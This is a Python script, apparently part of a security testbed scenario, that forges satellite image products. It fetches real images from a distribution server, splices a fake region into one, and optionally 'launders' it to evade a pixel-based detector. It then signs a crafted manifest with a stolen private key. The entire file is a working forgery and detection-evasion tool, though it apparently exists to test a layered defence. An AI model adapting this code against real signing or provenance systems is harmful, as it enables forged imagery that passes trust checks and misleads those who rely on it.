"""S2 - Faux produit signe avec la cle VOLEE (tourne sur eo-attacker).

L'attaquant a compromis le poste de signature du segment sol et exfiltre la cle privee.
Il fabrique une image falsifiee (collage d'une fausse zone), la signe avec la VRAIE cle et
des metadonnees plausibles. Pour la couche 1 du recepteur, tout est valide : signature d'une
cle de confiance, metadonnees coherentes, pas de rejeu -> PASSED. Seule la couche 2 (pixels)
peut voir la retouche faite avant la signature -> SUSPECTED.

    python3 forge.py --key /tmp/stolen_key.pem --key-id eo-ground-s2-2026a \
        --upstream http://192.168.56.10:8080 --out /tmp/forged

Dependances : Python 3, Pillow, numpy, cryptography. L'attaquant reconstitue le format du
manifeste et de la signature (le prefixe de domaine est un libelle public).
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import io
import json
import secrets
import urllib.request
from datetime import datetime, timezone
from pathlib import Path

import numpy as np
from cryptography.hazmat.primitives import serialization
from PIL import Image, ImageFilter

SIGNING_PREFIX = b"TSYP14-IMG-MANIFEST-v1\n"


def launder(arr: np.ndarray) -> np.ndarray:
    """Efface les traces de la retouche pour evader la couche 2 : recompression JPEG forte,
    reduction puis agrandissement, et leger flou. L'oeil voit encore le faux ; le detecteur
    pixel, lui, perd le signal (rappel sous blanchiment ~ 40-57 % en phase 1)."""
    img = Image.fromarray(arr)
    buf = io.BytesIO(); img.save(buf, format="JPEG", quality=35)        # JPEG agressif
    img = Image.open(io.BytesIO(buf.getvalue())).convert("RGB")
    w, h = img.size
    img = img.resize((max(8, int(w * 0.7)), max(8, int(h * 0.7))), Image.BILINEAR).resize((w, h), Image.BILINEAR)
    img = img.filter(ImageFilter.GaussianBlur(0.6))
    return np.asarray(img)


def signing_input(manifest: dict) -> bytes:
    body = json.dumps(manifest, sort_keys=True, separators=(",", ":"), ensure_ascii=False)
    return SIGNING_PREFIX + body.encode("utf-8")


def fetch(url: str) -> bytes:
    with urllib.request.urlopen(url, timeout=8) as r:
        return r.read()


def two_real_images(upstream: str):
    listing = json.loads(fetch(upstream + "/products/"))
    pngs = sorted(e["name"] for e in listing if e.get("type") == "file" and e["name"].endswith(".png"))
    if len(pngs) < 2:
        raise SystemExit("need at least 2 real products on the distribution server")
    target = np.asarray(Image.open(io.BytesIO(fetch(upstream + "/products/" + pngs[-1]))).convert("RGB"))
    donor = np.asarray(Image.open(io.BytesIO(fetch(upstream + "/products/" + pngs[-2]))).convert("RGB"))
    return target.copy(), donor


def splice(target: np.ndarray, donor: np.ndarray, rng: np.random.Generator):
    """Colle un bloc de l'image donneuse : une fausse 'structure' qui n'etait pas la."""
    h, w = target.shape[:2]
    bh, bw = max(8, h // 3), max(8, w // 3)
    y, x = int(rng.integers(0, h - bh + 1)), int(rng.integers(0, w - bw + 1))
    dh, dw = donor.shape[:2]
    dy, dx = int(rng.integers(0, dh - bh + 1)), int(rng.integers(0, dw - bw + 1))
    target[y:y + bh, x:x + bw] = donor[dy:dy + bh, dx:dx + bw]
    return target


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--key", required=True, help="chemin de la cle privee VOLEE (PEM)")
    ap.add_argument("--key-id", default="eo-ground-s2-2026a")
    ap.add_argument("--upstream", default="http://192.168.56.10:8080")
    ap.add_argument("--out", default="/tmp/forged")
    ap.add_argument("--sensor", default="WV-VHR")
    ap.add_argument("--lat", type=float, default=48.19)
    ap.add_argument("--lon", type=float, default=11.58)
    ap.add_argument("--launder", action="store_true", help="blanchir le faux pour evader la couche 2")
    ap.add_argument("--image", help="sign this ready-made image instead (S8: adversarial forgery)")
    a = ap.parse_args()

    key = serialization.load_pem_private_key(Path(a.key).read_bytes(), password=None)
    rng = np.random.default_rng()
    if a.image:                                       # S8 : faux deja fabrique (adversarial, hors ligne)
        forged = np.asarray(Image.open(a.image).convert("RGB"))
    else:
        target, donor = two_real_images(a.upstream)
        forged = splice(target, donor, rng)
        if a.launder:
            forged = launder(forged)

    now = datetime.now(timezone.utc).replace(microsecond=0)
    tag = "ADV" if a.image else "LAUNDERED" if a.launder else "FORGED"
    image_id = f"VHR-{now:%Y%m%dT%H%M%S}-{tag}"
    out = Path(a.out); out.mkdir(parents=True, exist_ok=True)
    png_path = out / f"{image_id}.png"
    buf = io.BytesIO(); Image.fromarray(forged).save(buf, format="PNG"); data = buf.getvalue()
    png_path.write_bytes(data)

    ts = now.strftime("%Y-%m-%dT%H:%M:%SZ")
    manifest = {
        "manifest_version": 1, "image_id": image_id, "file_name": png_path.name,
        "sha256": hashlib.sha256(data).hexdigest(), "size_bytes": len(data),
        "metadata": {"timestamp": ts, "sensor_id": a.sensor, "latitude": a.lat, "longitude": a.lon},
        "key_id": a.key_id, "nonce": secrets.token_hex(16), "signed_at": ts,
    }
    sig = key.sign(signing_input(manifest))
    (out / f"{image_id}.manifest.json").write_text(json.dumps(manifest, indent=2, ensure_ascii=False) + "\n",
                                                   encoding="utf-8")
    (out / f"{image_id}.manifest.sig").write_text(base64.b64encode(sig).decode() + "\n", encoding="ascii")
    print(f"forged {image_id}  signed with stolen key {a.key_id}", flush=True)
    print(image_id)                       # derniere ligne : l'identifiant, pour l'orchestration


if __name__ == "__main__":
    main()
